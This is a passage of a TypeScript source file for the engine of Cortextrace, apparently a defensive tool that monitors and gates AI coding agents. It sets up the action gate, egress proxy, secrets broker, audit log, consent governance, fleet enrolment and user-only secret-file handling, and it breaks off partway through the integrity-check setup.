import { createHash, randomBytes, randomUUID } from 'node:crypto';
import { existsSync, mkdirSync, readFileSync, renameSync, writeFileSync, createWriteStream, chmodSync, rmSync, statfsSync } from 'node:fs';
import { homedir, userInfo, platform, release, arch, cpus, totalmem, tmpdir } from 'node:os';
import { join } from 'node:path';
import { EventEmitter } from 'node:events';
import { execFileSync } from 'node:child_process';
import { ConfigStore, managedConfigPath, checkChange, configProblems, gateModeFor, internalHostAllowed, SYSTEM_CHANGE, type Config, type ChangeContext, type ReportSchedule } from './config.ts';
import { stringify as yamlStringify } from 'yaml';
import { Gate, type GateResult } from '../gate/gate.ts';
import { ComplianceService } from '../compliance/service.ts';
import { MarketplaceService } from '../marketplace/service.ts';
import { PolicyStore } from '../gate/policy-store.ts';
import { killTree } from '../gate/kill.ts';
import { startFleetLink, fleetDir, enrolDevice, type EnrolRequest } from '../fleet/link.ts';
import { IntegrityMonitor, verifyManifest, type IntegrityResult } from '../fleet/integrity.ts';
import { heartbeat, readRestarts } from '../fleet/watchdog.ts';
import { createPublicKey } from 'node:crypto';
import { ACTION_TARGET_MAX, actionFromEvent, actionRequestSchema, type ActionInput, type ActionRequest } from '../gate/action.ts';
import { evaluate, policyMatches, parsePolicies, type GatePolicy } from '../gate/policy.ts';
import type { Approval } from '../gate/approvals.ts';
import { approverMetrics } from '../gate/tiers.ts';
import { EgressPolicy, EGRESS_TEMPLATES } from '../egress/egress.ts';
import { EgressProxy, type ProxySession } from '../egress/proxy.ts';
import { SecretsHub, type DetectionInput } from '../broker/hub.ts';
import { BrokerError } from '../broker/broker.ts';
import type { Sealer } from '../egress/ca.ts';
import type { VaultConnector } from '../contracts/connectors.ts';
import { configAuditEntry } from './governance.ts';
import { AuditLog } from '../storage/audit.ts';
import { shipAnchors, verifyAudit, type RemoteAnchorConfig, type SendOutcome } from './remote-anchor.ts';
import { hookOwnership, curlProblem, curlVersionOutput } from '../adapters/builtin.ts';
import { isPlatformDataDir } from './paths.ts';
import { Logger, Metrics } from './observe.ts';
import { compileUserPatterns, redactValue, truncate, TRUNCATED } from './redact.ts';
import {
  eventSchema, makeEvent, severityRank, isAgentEventType, HOST_ID, SEVERITIES,
  type AgentEvent, type Detection, type EventInput, type Severity, type VerifyResult, type AuditInput,
} from './schema.ts';
import { Store, type EventQuery } from '../storage/db.ts';
import { AdapterRegistry, scanMcpConfigs, genericEvent } from '../adapters/registry.ts';
import type { HookContext, HookDecision } from '../adapters/types.ts';
import { normalizeOtlpLogs, normalizeOtlpMetrics, normalizeOtlpTraces } from '../adapters/otlp.ts';
import { Detector, summaryOf, effectivePolicies } from '../detection/detector.ts';
import { Advanced } from './advanced.ts';
import { computeRisk } from '../detection/risk.ts';
import { attackIds } from '../detection/mitre.ts';
import { AlertManager } from '../detection/alerts.ts';
import { DEFAULT_POLICIES, evaluatePolicies } from '../detection/policy.ts';
import type { AlertRow } from '../storage/db.ts';
import { buildReport, incidentStats, resolveBranding } from '../renderer/ui/report.ts';
import { localPostureFactors, localPostureInput, recordSnapshot, scorePosture, type Posture, type PostureSnapshot } from '../renderer/ui/posture.ts';
import { dueSchedules, deliverReport, periodDays, readState, writeState, lastSlot } from './report-schedule.ts';
import { Supervisor, type AgentHint, type Collector } from '../collectors/supervisor.ts';
import { createOsProbe, type OsProbe } from '../collectors/os.ts';
import { ProcessTracker, NetworkCollector } from '../collectors/process.ts';
import { FilesystemCollector, type WatchTarget } from '../collectors/filesystem.ts';
import { SensorManager } from '../sensor/manager.ts';
import { loadSensorTrust } from '../sensor/trust.ts';
import { buildSensorReport } from '../sensor/report.ts';
import { HookIntegrity } from './hook-integrity.ts';
import { SupplyService } from '../supply/service.ts';
import { shimCommand, type ShimCommand } from '../supply/mcp.ts';
import { Governance, type GovernanceOptions } from '../governance/service.ts';
import { isRisky } from '../gate/action.ts';
import { Integrations } from '../integrations/index.ts';
import { dnsLookupName } from '../detection/correlation.ts';

export const VERSION = '2.0.0-beta.3';
const QUEUE_LIMIT = 50_000;
const BATCH = 1000;

type Pending = EventInput & { agent_hint?: AgentHint; adapter_id?: string };

export interface EngineOptions {
  dataDir: string;
  /** how agents launch the MCP shim (shimCommand in supply/mcp.ts); null = not in this build; absent = CORTEXTRACE_CLI */
  shim?: ShimCommand | null;
  /** disable OS collectors (tests, headless ingest-only) */
  collectors?: boolean;
  probe?: OsProbe;
  notify?: (a: AlertRow, d: Detection) => void;
  home?: string;
  /** managed settings file (item 49); undefined = the OS default location, null = none */
  managedConfig?: string | null;
  /** headless engine (cli.ts): enables the CLI control path over the user-only socket. Never set by the desktop app. */
  headless?: boolean;
  /** WS-A: seals connector credentials and the CA key (Electron safeStorage); null = ACL'd 0600 files */
  sealer?: Sealer | null;
  sealWarning?: string | null;
  /** tests: replaces the vault connector factory */
  connectorFactory?: (vaultId: string, c: any) => VaultConnector;
  /** registry, OSV and threat-intel fetches (tests inject an offline or scripted fetcher) */
  supplyFetch?: (url: string, init?: RequestInit) => Promise<Response>;
  /** tests only: extra CA (PEM) trusted by the pinned registry fetcher */
  supplyPinCa?: string;
  /** signature tool runner for agent identity checks (tests) */
  identityExec?: (file: string, args: string[]) => Promise<string>;
  /** WS-D governance: key protector (safeStorage on the desktop), fleet transport, notification channels, replica store */
  governance?: GovernanceOptions;
}

/** User-only local socket: Unix domain socket in a 0700 directory, or a named pipe on Windows. */
export function socketPath(dataDir: string) {
  const id = createHash('sha256').update(dataDir).digest('hex').slice(0, 12);
  if (process.platform === 'win32') return `\\\\.\\pipe\\cortextrace-${id}`;
  const p = join(dataDir, 'run', 'api.sock');
  // sun_path is ~104 bytes on macOS; long data dirs fall back to the per-user temp dir.
  return Buffer.byteLength(p) < 100 ? p : join(tmpdir(), `cortextrace-${id}.sock`);
}

/** Writes a secret file readable by the current user only (POSIX 0600; on Windows the data dir is inside the user profile). */
export function writeSecretFile(file: string, content: string) {
  const tmp = `${file}.tmp`;
  if (process.platform === 'win32') {
    // Restrict the empty file first, then write the secret: it is never readable through an inherited ACL.
    writeFileSync(tmp, '');
    restrictToCurrentUser(tmp);
    writeFileSync(tmp, content); // overwriting keeps the explicit DACL
    renameSync(tmp, file); // a rename in the same directory keeps the file's own (protected) DACL
    return;
  }
  writeFileSync(tmp, content, { mode: 0o600 });
  renameSync(tmp, file);
  try { chmodSync(file, 0o600); } catch { /* not supported on all filesystems */ }
}

const SYSTEM32 = join(process.env.SystemRoot ?? 'C:\\Windows', 'System32');
/** Well-known SIDs, language-independent: LocalSystem and BUILTIN\Administrators. */
export const WINDOWS_ALLOWED_SIDS = ['S-1-5-18', 'S-1-5-32-544'] as const;
let userSid: string | null = null;
export function currentUserSid(): string {
  if (!userSid) {
    // Absolute path: a Git Bash / MSYS whoami earlier on PATH has different flags.
    const out = execFileSync(join(SYSTEM32, 'whoami.exe'), ['/user', '/fo', 'csv', '/nh'], { encoding: 'utf8', windowsHide: true });
    const m = /"(S-1-[0-9-]+)"/.exec(out);
    if (!m) throw new Error('could not determine the current user SID');
    userSid = m[1]!;
  }
  return userSid;
}

/**
 * Windows: replaces the file's DACL with an explicit, non-inherited one granting only the current user, SYSTEM and
 * Administrators. Fails closed: if this cannot be set, the secret is not written.
 */
export function restrictToCurrentUser(file: string) {
  execFileSync(join(SYSTEM32, 'icacls.exe'), [file, '/inheritance:r', '/grant:r', `*${currentUserSid()}:F`, ...WINDOWS_ALLOWED_SIDS.map((s) => `*${s}:F`)], { windowsHide: true, stdio: 'ignore' });
}

/**
 * Random UUID generated on first run and kept in device.json. Deliberately not derived from the hostname: it is an
 * identifier for this installation, not for the machine, and reveals nothing about it.
 */
export function loadDeviceId(dataDir: string): string {
  const file = join(dataDir, 'device.json');
  try {
    const d = JSON.parse(readFileSync(file, 'utf8'));
    if (typeof d.device_id === 'string' && /^[0-9a-f]{8}-[0-9a-f]{4}-4[0-9a-f]{3}-[89ab][0-9a-f]{3}-[0-9a-f]{12}$/.test(d.device_id)) return d.device_id;
  } catch { /* first run or unreadable: create */ }
  if (existsSync(file)) renameSync(file, `${file}.invalid-${Date.now()}`); // keep a broken file for inspection, never overwrite silently
  const id = randomUUID();
  mkdirSync(dataDir, { recursive: true });
  writeSecretFile(file, JSON.stringify({ device_id: id, created_at: new Date().toISOString() }));
  return id;
}

export interface RejectedRequest { ts: number; via: 'tcp' | 'socket'; method: string; path: string; status: number; reason: string }

export interface StreamBatch {
  events: (AgentEvent & { summary: string })[];
  detections: Detection[];
  alerts: AlertRow[];
}

const FALLBACK_NAMES: Record<string, string> = { 'llm-client': 'Unidentified LLM client', unknown: 'Unknown agent' };

const dayOf = (ts: number) => new Date(ts).toISOString().slice(0, 10);

export class Engine extends EventEmitter {
  readonly config: ConfigStore;
  readonly store: Store;
  readonly log: Logger;
  readonly metrics = new Metrics();
  readonly registry: AdapterRegistry;
  readonly detector: Detector;
  /** WS-G: anomaly, canaries, usage, browser automation, rollback snapshots, sandbox */
  readonly adv: Advanced;
  readonly alerts: AlertManager;
  readonly policies: PolicyStore;
  readonly compliance: ComplianceService;
  readonly marketplace: MarketplaceService;
  readonly gate: Gate;
  readonly egress: EgressPolicy;
  /** WS-B: MCP inventory and shim, package checks, injection taint, classification, git, LLM, identity, threat intel */
  readonly supply: SupplyService;
  readonly proxy: EgressProxy;
  /** WS-A: secrets broker, vault credentials, redaction, local CA, correlation (items 5 to 8) */
  readonly hub: SecretsHub;
  /** WS-E: SIEM export, identity, notifications, posture, mail, labels, inventory, accounts */
  readonly connectors: Integrations;
  /** set by the desktop app: a human can answer held actions here; notified when an action is held or resolved */
  gateUi: { attached: boolean; held: (a: Approval) => void; resolved: (a: Approval) => void; asked?: (a: Approval) => void } = { attached: false, held: () => {}, resolved: () => {} };
  private blocked: { id: string; ts: number; session_id: string; agent_type: string; host: string; port: number; reason: string; requested: string | null }[] = [];
  private dohFlagged = new Set<string>();
  readonly tokens: { api: string; ingest: string; issued_at: number };
  readonly audit: AuditLog;
  /** consent gate, escalation, backups and retention (WS-D, items 76 to 79 and 81) */
  readonly gov: Governance;
  readonly home: string;
  readonly headless: boolean;
  /** random per-installation id (device.json), used with the remote anchor receiver; M4 enrolment maps it to the issued identity */
  readonly deviceId: string;
  /** listener state, filled in by the runtime */
  interfaces = { tcp: { enabled: false, listening: false, port: 0 }, socket: { enabled: false, listening: false, path: '' }, control_cli: false };
  private rejected: RejectedRequest[] = [];
  lastVerify: VerifyResult | null = null;
  remoteStatus: (SendOutcome & { at: number }) | null = null;
  readonly health = { db_ok: true, db_detail: 'ok', db_recovered_from: null as string | null, started_at: Date.now() };
  tracker: ProcessTracker | null = null;
  fs: FilesystemCollector | null = null;
  supervisor: Supervisor | null = null;
  /** privileged endpoint sensor channel (items 62 to 75): inert unless sensor.enabled and started with trust material */
  readonly sensor: SensorManager;
  /** item 38: the canary matcher sets this to be told about every DNS lookup the sensor reports */
  canaryDns: ((host: string, pid: number | null, at: number) => void) | null = null;

  private queue: Pending[] = [];
  private flushTimer: NodeJS.Timeout | null = null;
  private timers: NodeJS.Timeout[] = [];
  private flushing: Promise<void> | null = null;
  private recentHookCommands = new Map<string, number>();
  private recentFilePaths = new Map<string, number>();
  private recentKeys = new Map<string, number>();
  private toolStarts = new Map<string, number>();
  private hookSessionWorkspaces = new Map<string, { workspace: string; hint: AgentHint; last: number }>();
  private dirtySessions = new Set<string>();
  private dirtyAgents = new Set<string>();
  private samples: { ts: number; events: number; dropped: number; queue: number; cpu: number; rss: number; ingest_p95: number }[] = [];
  private lastSampleEvents = 0;
  private lastSampleDropped = 0;
  private otlpExportBuffer: AgentEvent[] = [];

  private opts: EngineOptions;

  constructor(opts: EngineOptions) {
    super();
    this.opts = opts;
    this.setMaxListeners(50);
    mkdirSync(opts.dataDir, { recursive: true });
    this.home = opts.home ?? homedir();
    this.log = new Logger(join(opts.dataDir, 'logs'));
    const freshConfig = !existsSync(join(opts.dataDir, 'config.json'));
    this.config = new ConfigStore(opts.dataDir, opts.managedConfig === undefined ? managedConfigPath() : opts.managedConfig);
    if (freshConfig) this.config.update({ policies: DEFAULT_POLICIES });
    if (this.config.lastError) this.log.error('config', this.config.lastError);
    for (const problem of configProblems(this.cfg())) this.log.error('config', problem);
    this.store = this.openStore(join(opts.dataDir, 'cortextrace.db'));
    this.headless = !!opts.headless;
    this.deviceId = loadDeviceId(opts.dataDir);
    this.audit = new AuditLog(this.store, join(opts.dataDir, 'audit-anchors.jsonl'));
    this.config.onAudit = (before, after, ctx, w) => {
      const entry = this.audit.append(configAuditEntry(before, after, ctx, w));
      this.gov.onConfigChange(before, after, ctx, w, entry.seq);
    };
    this.gov = new Governance({
      ...opts.governance, store: this.store, cfg: () => this.cfg(), audit: this.audit, dataDir: opts.dataDir, deviceId: this.deviceId, appVersion: VERSION,
      emit: (e) => this.enqueue({ ...e, adapter_id: 'cortextrace' }),
      alert: (id, title, reason, sev) => this.raiseSystemAlert(id, title, reason, sev),
      // item 79: the reporting manager and the managers above come from the identity connector (item 25); none known routes to IT only and flags it
      managerOf: (userId) => {
        const idn = this.connectors?.identity;
        const chain: string[] = [];
        let key = userId;
        for (let i = 0; i < 3 && key; i++) { const m = idn?.managerOf(key); if (!m || chain.includes(m.email)) break; chain.push(m.email); key = m.email; }
        return { manager: chain[0] ?? null, chain: chain.slice(1) };
      },
      log: (m, d) => this.log.warn('governance', m, d), stopped: () => this.stopped,
      onStateChange: () => { if (this.stopped) return; try { this.refreshHooks(); } catch (e) { this.log.warn('integrations', 'hook refresh after consent change failed', { error: (e as Error).message }); } this.emit('consent', this.gov.consent.state()); this.refreshSensor(); },
    });
    this.tokens = this.issueTokens();
    this.registry = new AdapterRegistry(this.cfg().custom_agents);
    this.config.onChange((c) => this.registry.setCustom(c.custom_agents));
    // Gate settings shape the installed hook commands (fail-closed fallback, hold time): rewrite ours when they change.
    let gateShape = JSON.stringify([this.cfg().gate, this.cfg().features.gate]);
    this.config.onChange((c) => {
      const next = JSON.stringify([c.gate, c.features.gate]);
      if (next !== gateShape) { gateShape = next; try { this.refreshHooks(); } catch (e) { this.log.warn('integrations', 'hook refresh after gate change failed', { error: (e as Error).message }); } }
    });
    this.detector = new Detector(this.store, () => this.cfg());
    this.adv = new Advanced(this);
    this.policies = new PolicyStore(this.store);
    this.policies.onIntegrityProblem = (m) => this.raiseSystemAlert('policy.integrity', 'Gate policy failed its integrity check', m);
    this.policies.requireSigned = this.cfg().policy.require_signature;
    this.config.onChange((c) => { if (c.policy.require_signature !== this.policies.requireSigned) { this.policies.requireSigned = c.policy.require_signature; this.policies.reload(); } });
    this.policies.reload();
    this.gate = this.makeGate(); // closures reach alerts/audit lazily
    this.marketplace = new MarketplaceService(this);
    this.compliance = new ComplianceService(this, opts.dataDir, () => this.marketplace.activeMappings());
    this.egress = new EgressPolicy(this.store);
    this.proxy = new EgressProxy({
      decide: (sess, host, port, url) => this.egressDecide(sess, host, port, url),
      onBlocked: (sess, host, port, reason) => this.egressBlocked(sess, host, port, reason),
      onResolved: (host, ips) => this.egress.noteResolved(host, ips),
      selfPorts: () => [this.cfg().api.port, this.cfg().monitoring.otlp.port, this.cfg().egress.port],
      outbound: (sess, host) => this.hub.outbound(sess, host),
      onRedaction: (sess, host, hits, dir) => this.hub.onRedaction(sess, host, hits, dir),
      inspect: (sess, host, port, method, bytes) => this.hub.egress({ session_id: sess.session_id, agent_type: sess.agent_type, pid: sess.root_pid, host, port, bytes, method, via: 'proxy' }, true),
      intercept: (sess, host) => this.hub.intercept(sess, host),
    });
    this.hub = new SecretsHub({
      store: this.store, cfg: () => this.cfg(), gate: this.gate, deviceId: this.deviceId, dataDir: opts.dataDir, home: this.home,
      audit: (a) => { this.audit.append(a); }, enqueue: (e) => this.enqueue({ ...e, adapter_id: e.adapter_id ?? e.agent_type }),
      alert: (ruleId, title, reason, severity, sessionId, agentType) => this.raiseSystemAlert(ruleId, title, reason, severity, sessionId, agentType),
      detect: (d) => this.raiseDetection(d),
      probe: () => this.opts.probe ?? null, treeOf: (pid) => (pid != null ? this.tracker?.owner.get(pid) ?? null : null),
      sealer: opts.sealer ?? null, sealWarning: opts.sealWarning ?? null, writeSecret: (f, c) => writeSecretFile(f, c),
      isStopped: () => this.stopped, isKilled: (id) => this.gate.isKilled(id), connectorFactory: opts.connectorFactory,
      onRedaction: (r) => this.emit('redaction', r),
    });
    this.sensor = new SensorManager({
      deviceId: this.deviceId, cfg: () => this.cfg(), enqueue: (e) => this.enqueue(e), audit: (a) => this.audit.append(a),
      alert: (id, title, reason, sev) => this.raiseSystemAlert(id, title, reason, sev, null, 'device'), stopped: () => this.stopped, db: this.store.db,
      dnsObserver: (h, pid, at) => this.canaryDns?.(h, pid, at),
      fileObserver: (p, pid) => this.hookIntegrity.onFileActivity(p, pid),
      consentAllows: () => this.gov.gateRestriction() === null,
      handlers: { wipeSelective: async () => { const r = this.gov.consent.wipeWorkProfile(); if (r.held) throw new Error('a legal hold pauses the wipe'); return { removed: r.deleted }; } },
    });
    this.hookIntegrity = new HookIntegrity({
      adapters: () => this.registry.all(), home: () => this.home, audit: (a) => this.audit.append(a), stopped: () => this.stopped,
      emit: (e) => this.enqueue({ ...e, adapter_id: 'cortextrace' }), alert: (id, title, reason) => this.raiseSystemAlert(id, title, reason, 'CRITICAL'),
      escalate: (detail) => { if (this.cfg().consent.device_mode !== 'personal') this.gov.escalations.raise({ trigger: 'protection_disabled', user_id: this.gov.userId, device_id: this.deviceId, caused_by: 'unknown', detail }); },
    });
    this.alerts = new AlertManager(this.store, () => this.cfg(), this.log, join(opts.dataDir, 'alerts.jsonl'), (a, d) => {
      this.opts.notify?.(a, d);
      this.emit('notify', a, d);
    });
    this.supply = new SupplyService({
      store: this.store, cfg: () => this.cfg(), home: this.home, dataDir: opts.dataDir, deviceId: this.deviceId,
      shim: opts.shim === undefined ? shimCommand(process.env, null) : opts.shim,
      audit: (a) => { this.audit.append(a); },
      alert: (ruleId, title, reason, severity, sessionId, agentType) => this.raiseSystemAlert(ruleId, title, reason, severity, sessionId, agentType),
      enqueue: (e) => this.enqueue(e as Pending),
      decide: (input, o) => this.gate.decide(input, o),
      warn: (c, m, meta) => this.log.warn(c, m, meta),
      stopped: () => this.stopped,
      learnedHosts: (t) => this.egress.learned(t).map((l) => l.host),
      fetch: opts.supplyFetch, pinCa: opts.supplyPinCa, identityExec: opts.identityExec,
    });
    this.connectors = new Integrations(this);
  }

  cfg(): Config {
    return this.config.current;
  }

  private makeGate(): Gate {
    return new Gate({
      store: this.store, cfg: () => this.cfg(), policies: this.policies, v1Policies: () => effectivePolicies(this.cfg()),
      audit: (a) => { this.audit.append(a); },
      alert: (ruleId, title, reason, severity, sessionId, agentType) => this.raiseSystemAlert(ruleId, title, reason, severity, sessionId, agentType),
      emit: (e) => this.enqueue({ ...e, adapter_id: e.agent_type }),
      integrityFailure: () => this.selfIntegrity?.failure() ?? null,
      // a device connected to its fleet server has approvers in the console, also without a desktop app
      hasApprover: () => this.gateUi.attached || !!this.fleetLink?.agent.online,
      onQuestion: (a) => this.gateUi.asked?.(a),
      onHeld: (a, matched) => { this.emit('gate.held', a, matched); this.gateUi.held(a); this.connectors.track('approval.cards', () => this.connectors.notify.onApprovalHeld(a)); },
      onResolved: (a) => { this.emit('gate.resolved', a); this.gateUi.resolved(a); },
      onEscalated: (a, who) => { this.emit('gate.escalated', a, who); this.connectors.track('approval.cards', () => this.connectors.notify.onApprovalHeld(a, who)); },
      killSession: (id, ctx) => this.killSession(id, ctx),
      extraHits: (e) => this.connectors.gateHits(e),
      onAccessGranted: (a, ctx) => this.grantAccess(a, ctx),
      checks: (req, ev) => this.supply.gateChecks(req, ev),
      classify: (req) => this.supply.classify(req),
      decided: (req, r) => this.supply.decided(req, r),
      extra: (req, ev) => this.adv.gateExtra(req, ev),
    });
  }

  private openStore(path: string): Store {
    try {
      const s = new Store(path);
      const check = s.integrityCheck();
      if (check.ok) return s;
      s.close();
      throw new Error(`integrity check failed: ${check.detail}`);
    } catch (e) {
      // Corruption is detected, the damaged file is preserved for forensics, and monitoring continues on a fresh database.
      const moved = `${path}.corrupt-${Date.now()}`;
      try { if (existsSync(path)) renameSync(path, moved); } catch { /* keep going */ }
      for (const ext of ['-wal', '-shm']) { try { if (existsSync(path + ext)) renameSync(path + ext, moved + ext); } catch { /* ignore */ } }
      this.health.db_ok = false;
      this.health.db_detail = (e as Error).message;
      this.health.db_recovered_from = moved;
      this.log.error('storage', 'database unusable; moved aside and recreated', { moved, error: (e as Error).message });
      return new Store(path);
    }
  }

  /**
   * Fresh 256-bit tokens on every launch (item 34). tokens.json keeps its v1 shape for SDKs and scripts; ingest.header
   * is what installed hooks read at call time, so rotation never requires editing agent configs.
   */
  private issueTokens() {
    const t = { api: randomBytes(32).toString('hex'), ingest: randomBytes(32).toString('hex'), issued_at: Date.now() };
    writeSecretFile(join(this.opts.dataDir, 'tokens.json'), JSON.stringify({ api: t.api, ingest: t.ingest }));
    writeSecretFile(this.ingestHeaderFile, `Authorization: Bearer ${t.ingest}\n`);
    // The control token exists only while a headless engine runs; one left by a crashed run must never stay valid.
    rmSync(this.controlTokenFile, { force: true });
    return t;
  }

  get ingestHeaderFile() { return join(this.opts.dataDir, 'ingest.header'); }
  get controlTokenFile() { return join(this.opts.dataDir, 'control.token'); }
  get dataDir() { return this.opts.dataDir; }

  /**
   * Hook context for one agent. failClosed follows the gate: in observe mode (the personal default) hooks stay fail-open
   * exactly as in v0.1; in ask_on_risky and enforce, risky pre-execution hooks block when Cortextrace is unreachable.
   */
  hookContext(adapterId?: string): HookContext {
    const c = this.cfg();
    const mode = adapterId ? gateModeFor(c, adapterId) : c.gate.mode;
    return {
      apiBase: `http://127.0.0.1:${c.api.port}`, ingestHeaderFile: this.ingestHeaderFile, otlpBase: `http://127.0.0.1:${c.monitoring.otlp.port}`,
      unixSocket: !c.api.tcp_enabled && c.api.socket_enabled && process.platform !== 'win32' ? socketPath(this.opts.dataDir) : null,
      // restricted mode (consent withdrawn or not yet given on a managed device) fails closed too
      failClosed: c.features.gate && ((mode !== 'observe' && c.gate.fail_mode === 'closed_for_risky') || this.gov.gateRestriction() !== null),
      holdSeconds: c.gate.timeout_s,
    };
  }

  // ---------- lifecycle ----------
  start() {
    if (this.opts.collectors !== false) {
      const probe = this.opts.probe ?? createOsProbe();
      this.opts.probe = probe; // the broker's caller check reads it too
      const cfg = () => this.cfg().monitoring;
      this.tracker = new ProcessTracker(probe, this.registry, () => cfg().process);
      const net = new NetworkCollector(probe, this.tracker, () => cfg().network, () => [this.cfg().api.port, this.cfg().monitoring.otlp.port]);
      this.fs = new FilesystemCollector(() => this.watchTargets(), () => cfg().filesystem, (p) => this.wasRecentlyReported(p));
      const collectors: Collector[] = [this.tracker, net, this.fs];
      // Collectors do not run before consent on managed devices, and stop on withdrawal (item 76, M4 exit criterion).
      this.supervisor = new Supervisor(collectors, (e) => this.enqueue(e), this.log, this.metrics, () => this.cfg().monitoring.paused || !this.gov.consent.collecting());
      this.supervisor.start();
    }
    const every = (ms: number, fn: () => void) => {
      const t = setInterval(() => { try { fn(); } catch (e) { this.log.error('engine', 'periodic task failed', { error: (e as Error).message }); } }, ms);
      t.unref();
      this.timers.push(t);
    };
    this.discoverInstalled();
    this.refreshHooks();
    // item 31: hooks removed or altered by anything but CorteXtrace are a CRITICAL protection_disabled (also checked on the sensor's file events)
    this.hookIntegrity.rebaseline();
    every(15_000, () => this.hookIntegrity.check());
    void this.hub.broker.sweep().catch((e) => this.log.warn('broker', 'startup lease sweep failed', { error: (e as Error).message }));
    try { this.hub.scanRawKeys(); } catch (e) { this.log.warn('broker', 'raw-key scan failed', { error: (e as Error).message }); }
    every(this.cfg().broker.health_interval_s * 1000, () => void this.hub.broker.healthCheck().catch(() => {}));
    every(6 * 3600_000, () => this.hub.scanRawKeys());
    every(this.cfg().audit.anchor_interval_s * 1000, () => this.anchorAudit());
    every(60_000, () => void this.shipAnchors());
    every(60_000, () => this.runReportSchedules());
    every(24 * 3600_000, () => void this.verifyAudit());
    every(24 * 3600_000, () => { if (!this.stopped) void this.compliance.snapshotAll().catch((e: Error) => { if (!this.stopped) this.log.warn('compliance', 'daily snapshot failed', { error: e.message }); }); });
    every(this.cfg().monitoring.discovery_interval_ms, () => this.discoverInstalled());
    every(3600_000, () => this.retention());
    every(60_000, () => void this.gov.tick().catch((e) => this.log.error('governance', 'tick failed', { error: (e as Error).message })));
    every(24 * 3600_000, () => this.gov.retention());
    every(24 * 3600_000, () => this.integrity());
    every(10_000, () => this.sample());
    every(30_000, () => this.recomputeAgentRisk());
    this.supply.start(every);
    this.fleetLink = startFleetLink(this, { dir: fleetDir(this.opts.dataDir), version: VERSION });
    void this.managedEnrol();
    every(60_000, () => void this.managedEnrol());
    this.startIntegrity();
    this.connectors.start();
    this.refreshSensor();
    this.log.info('engine', 'started', { version: VERSION, data_dir: this.opts.dataDir, fleet: !!this.fleetLink });
  }

  /**
   * Items 62, 69, 70, 75, 76 (WSH-20, WSH-22): the one place the privileged sensor channel is started or stopped. It runs at engine start and again
   * whenever consent or the applied privileged bundle changes. The channel opens only when sensor.enabled, the device is in managed mode, the
   * consent gate allows (notice acknowledged, not restricted), fleet keys, a pinned sensor install key and a given consent record exist; the
   * activation itself is verified again by the sensor manager and the sensor. Otherwise it is stopped (fail closed).
   */
  refreshSensor() {
    if (this.stopped || !this.sensor) return;
    try {
      const { device_id: _d, audit_seq: _a, tier: _t, ...rec } = this.gov.consent.latest() ?? ({} as never); // the record exactly as signed (the wire schema is strict)
      const r = this.cfg().sensor.enabled && this.gov.gateRestriction() === null
        ? loadSensorTrust({ dataDir: this.opts.dataDir, fleetDir: fleetDir(this.opts.dataDir), deviceMode: this.cfg().consent.device_mode, osUser: this.gov.userId, engineVersion: VERSION,
          consentKeyPem: this.gov.keys.publicKeyPem(), consentRecord: 'consent_id' in rec ? JSON.stringify(rec) : null })
        : null;
      if (!r || !r.ok) { this.sensor.stop(); return; }
      if (r.trust.consent === null) this.sensor.stop();
      else if (this.sensor.running) this.sensor.update({ bundle: r.trust.bundle, consent: r.trust.consent });
      else this.sensor.start(r.trust);
    } catch (e) { this.log.warn('sensor', 'sensor refresh failed; the channel stays closed', { error: (e as Error).message }); this.sensor.stop(); }
  }

  /** Items 63, 71, 73, 75: what this device tells the fleet. Only a managed device whose user has acknowledged the notice reports (item 63: inventory only after consent). */
  sensorReport() {
    if (this.stopped || this.cfg().consent.device_mode !== 'managed' || this.gov.gateRestriction() !== null) return null;
    return buildSensorReport({ db: this.store.db, deviceId: this.deviceId, status: this.sensor.status(), withInventory: true });
  }

  /** item 31: notices hook entries removed or altered outside CorteXtrace */
  readonly hookIntegrity: HookIntegrity;

  /** true from the start of stop(): work deferred from engine events must check it before touching the store */
  stopped = false;
  fleetLink: ReturnType<typeof startFleetLink> = null;

  /** Joins a fleet while running (items 17, 49) and starts the link. A device belongs to one fleet: leaving one is a separate, deliberate step. */
  async enrol(o: EnrolRequest, ctx: ChangeContext): Promise<{ device_id: string; tenant_id: string }> {
    if (this.fleetLink) throw new Error('this computer is already connected to a fleet server');
    const set = (this.config.managed as { fleet?: { server_url?: string } }).fleet?.server_url;
    if (set && set !== o.server_url) throw new Error('managed_setting_locked: the fleet server is set by your organisation');
    const c = await enrolDevice(this.opts.dataDir, o, VERSION);
    if (this.stopped) return c.state;
    this.config.update({ fleet: { server_url: o.server_url } }, ctx);
    this.fleetLink = startFleetLink(this, { dir: fleetDir(this.opts.dataDir), version: VERSION });
    this.refreshSensor();
    this.log.info('fleet', 'enrolled', { device_id: c.state.device_id, server: o.server_url });
    return { device_id: c.state.device_id, tenant_id: c.state.tenant_id };
  }

  private enrolling = false;
  /** Item 49: device management left a server address and a token file. Tried again every minute until the server answers. */
  private async managedEnrol() {
    const f = this.cfg().fleet;
    if (this.fleetLink || this.enrolling || this.stopped || !f.server_url || !f.enrolment_token_file || !existsSync(f.enrolment_token_file)) return;
    this.enrolling = true;
    try {
      const token = readFileSync(f.enrolment_token_file, 'utf8').trim();
      if (!token) return;
      await this.enrol({ server_url: f.server_url, token, ...(f.ca_sha256 ? { ca_sha256: f.ca_sha256 } : {}) }, { actor: { type: 'system', id: 'mdm', role: null, via: 'managed.json' }, reason: 'enrolled by device management' });
      // the folder belongs to the administrator: when the file cannot be deleted it is emptied
      try { rmSync(f.enrolment_token_file); } catch { try { writeFileSync(f.enrolment_token_file, ''); } catch (e) { this.log.warn('fleet', 'the used enrolment token could not be removed', { error: (e as Error).message }); } }
    } catch (e) { if (!this.stopped) this.log.warn('fleet', 'enrolment failed, next try in a minute', { error: (e as Error).message }); } finally { this.enrolling = false; }
  }
  selfIntegrity: IntegrityMonitor | null = null;

  /**
   * Item 31 (user space): when a managed install ships `<data>/fleet/integrity.json` ({ root, signed manifest, publisher_pem }),
   * the app files and config.json are checked now and every 10 minutes. A mismatch is a CRITICAL audit entry, alert and
   * `integrity_failed` event, and the gate refuses risky actions until it is repaired. Personal installs have no such file: unchanged.
   * The watchdog's restart records (restarts.jsonl, same directory) are audited here too.
   */
  private startIntegrity() {
    const dir = fleetDir(this.opts.dataDir);
    const sys = { type: 'system' as const, id: 'self-protect', role: null, via: 'engine' };
    try {
      const restarts = readRestarts(dir, Number(this.audit.kvGet('watchdog.cursor') ?? 0));
      for (const r of restarts.entries) this.audit.append({ actor: sys, action: 'protection.engine_restarted', category: 'protection', target: 'engine', reason: String(r.cause ?? r.event), after: { ...r, severity: r.event === 'gave_up' ? 'HIGH' : 'INFO' } });
      this.audit.kvSet('watchdog.cursor', String(restarts.next));
    } catch { /* no watchdog records */ }
    const f = join(dir, 'integrity.json');
    if (!existsSync(f)) return;
    try {
